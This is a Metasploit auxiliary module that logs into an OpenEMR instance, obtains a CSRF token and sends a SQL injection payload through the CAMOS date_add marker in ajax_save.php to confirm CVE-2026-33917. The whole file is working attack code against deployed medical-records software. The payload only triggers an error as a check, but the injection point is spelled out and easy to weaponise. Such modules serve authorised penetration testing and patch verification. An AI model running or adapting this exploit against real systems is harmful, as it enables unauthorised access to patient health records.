##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 Authenticated SQL Injection in CAMOS content parser',
        'Description' => %q{
          Authenticated SQL injection (CWE-89) in the CAMOS form content parser of OpenEMR
          prior to 8.0.0.3. interface/forms/CAMOS/ajax_save.php calls process_commands()
          on the POST 'content', which parses a /*date_add:: <days> */ marker and
          concatenates <days> into a SELECT (interval <days> day ... from form_encounter)
          via add_escape_custom(), which escapes quotes but not arithmetic or subqueries.
          An authenticated user can inject SQL via the date_add argument. CSRF-gated
          (csrf_token_form). The injection fires before the later form write, so
          confirmation performs no data modification.
        },
        'Author' => [
          'AMENDER',
          'Rezwanul Haque'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-33917']
        ],
        'DisclosureDate' => 'Mar 26, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [false, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default'])
      ]
    )
  end

  def run
    cookies = do_login
    return if cookies.nil?

    csrf_token = get_csrf_token(cookies)
    unless csrf_token
      print_error('Failed to obtain CSRF token')
      return
    end

    print_status("CSRF token obtained: #{csrf_token[0..20]}...")

    # Send benign baseline request
    print_status('Sending benign baseline request...')
    benign_content = 'note /*date_add:: 1 */ end'
    benign_res = send_camos_request(cookies, csrf_token, benign_content)

    unless benign_res
      print_error('Benign request failed')
      return
    end

    benign_body = benign_res.body.to_s.downcase
    benign_has_error = benign_body.include?('sql statement failed') || benign_body.include?('query error')

    # Send injection payload
    marker = 'amndr_no_such_tbl_x7'
    print_status('Sending SQL injection payload...')
    inject_content = "note /*date_add:: 1-(select 1 from #{marker}) */ end"
    inject_res = send_camos_request(cookies, csrf_token, inject_content)

    unless inject_res
      print_error('Injection request failed')
      return
    end

    inject_body = inject_res.body.to_s

    # Check for session/site errors
    if inject_body.include?('Site ID is missing')
      print_error('Site ID is missing from session - authentication may have expired')
      return
    end

    inject_body_lower = inject_body.downcase
    inject_has_error = (inject_body_lower.include?('sql statement failed') ||
                        inject_body_lower.include?('query error')) &&
                       inject_body.include?(marker)

    # Confirm vulnerability with differential analysis
    if inject_has_error && !benign_has_error
      print_good('CVE-2026-33917 CONFIRMED - SQL injection via CAMOS date_add in ajax_save.php')

      # Extract and display the error message
      error_idx = inject_body_lower.index('sql statement failed')
      if error_idx
        snippet = inject_body[error_idx, 300]
        print_good("Evidence: #{snippet}")
      end

      report_vuln(
        host: rhost,
        port: rport,
        name: name,
        refs: references,
        info: 'SQL injection confirmed via differential error-based detection'
      )
    else
      print_error("Not confirmed (no differential SQL error). Injection response head: #{inject_body[0, 160]}")
    end
  end

  def do_login
    # Phase 1: Seed the session with a GET to login.php
    print_status('Seeding PHP session...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login.php'),
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response from login.php')
      return nil
    end

    cookies = res.get_cookies
    if cookies.to_s.empty?
      print_error('No session cookie received')
      return nil
    end

    vprint_status("Session cookie obtained: #{cookies[0..60]}...")

    # Phase 2: POST login credentials
    print_status('Authenticating...')
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response from login POST')
      return nil
    end

    # Update cookies if rotated
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    # Check for login failure
    location = res.headers['Location'].to_s
    if location.include?('login_screen.php') || location.include?('error=1') ||
       res.body.to_s.include?('login_screen.php')
      print_error('Login failed - check credentials')
      return nil
    end

    # Two-phase login: must follow the token_main redirect to finalize authentication
    unless location.include?('token_main')
      print_error('Login did not return token_main redirect - authentication may have failed')
      return nil
    end

    print_status('Following token_main redirect to finalize session...')

    # Build the redirect URI
    redirect_uri = build_redirect_uri(location)

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => redirect_uri,
      'cookie' => cookies
    )

    unless res
      print_error('Failed to follow token_main redirect')
      return nil
    end

    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    print_good('Authentication successful')
    cookies
  end

  def build_redirect_uri(location)
    if location.start_with?('http')
      # Full URL - extract path and query
      uri = URI.parse(location)
      path = uri.path
      path += "?#{uri.query}" if uri.query
      path
    elsif location.start_with?('/')
      # Absolute path
      location
    else
      # Relative path - relative to /interface/main/
      normalize_uri(target_uri.path, 'interface', 'main', location)
    end
  end

  def get_csrf_token(cookies)
    print_status('Fetching CSRF token...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php'),
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res && res.body
      return nil
    end

    body = res.body.to_s

    # Try both attribute orderings for csrf_token_form
    match = body.match(/name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/i)
    match ||= body.match(/value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/i)

    match ? match[1] : nil
  end

  def send_camos_request(cookies, csrf_token, content)
    send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'forms', 'CAMOS', 'ajax_save.php'),
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'csrf_token_form' => csrf_token,
        'category' => 'x',
        'subcategory' => 'x',
        'item' => 'x',
        'content' => content
      }
    )
  end
end
